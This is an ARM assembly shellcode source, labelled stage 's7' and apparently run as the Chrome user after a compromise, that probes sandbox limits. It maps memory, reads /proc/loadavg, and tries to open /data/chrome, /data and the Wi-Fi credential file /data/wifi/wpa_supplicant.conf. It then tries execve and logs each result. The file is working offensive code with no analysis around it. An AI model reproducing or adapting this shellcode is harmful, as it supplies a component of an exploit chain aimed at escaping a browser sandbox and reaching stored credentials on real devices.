.arm
.syntax unified
.global _start
@ s7: disambiguate open()/read()/execve from shellcode (uid=chrome)
@   18 = open("/proc/loadavg", O_RDONLY)   [chars we might read]
@   1c = read(fd, buf, 32) length
@   20 = first 4 bytes of buf (as u32)  -> if loadavg text "0.xx" then readable
@   24 = open("/data/chrome", O_RDONLY|O_DIRECTORY)
@   28 = open("/data", O_RDONLY|O_DIRECTORY)
@   2c = open("/data/wifi/wpa_supplicant.conf", O_RDONLY)
@   30 = execve("/bin/true", NULL, NULL) return (if reached: -errno or won't return)
@   34 = getpid
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    @ clear buf 0x60..0x80
    mov r2, #0
    mov r3, #0
1:  str r3, [r11, r2]
    add r2, r2, #4
    cmp r2, #0x20
    bne 1b
    @ open /proc/loadavg
    adr r0, p_load
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x18]
    cmp r0, #0
    blt o2
    mov r4, r0
    mov r0, r4
    add r1, r11, #0x60
    mov r2, #0x20
    mov r7, #3
    svc #0
    str r0, [r11, #0x1c]
    ldr r3, [r11, #0x60]
    str r3, [r11, #0x20]
o2:
    @ open /data/chrome dir
    adr r0, p_dchr
    movw r1, #0
    movt r1, #0x1
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x24]
    @ open /data dir
    adr r0, p_data
    movw r1, #0
    movt r1, #0x1
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x28]
    @ open wpa conf
    adr r0, p_wpa
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x2c]
    @ getpid
    mov r7, #20
    svc #0
    str r0, [r11, #0x34]
    @ execve("/bin/true") - expect -EPERM or SIGSYS
    adr r0, p_true
    mov r1, #0
    mov r2, #0
    mov r7, #11
    svc #0
    str r0, [r11, #0x30]
    mov r0, r11
    pop {r4-r11, pc}
p_load: .asciz "/proc/loadavg"
p_dchr: .asciz "/data/chrome"
p_data: .asciz "/data"
p_wpa:  .asciz "/data/wifi/wpa_supplicant.conf"
p_true: .asciz "/bin/true"
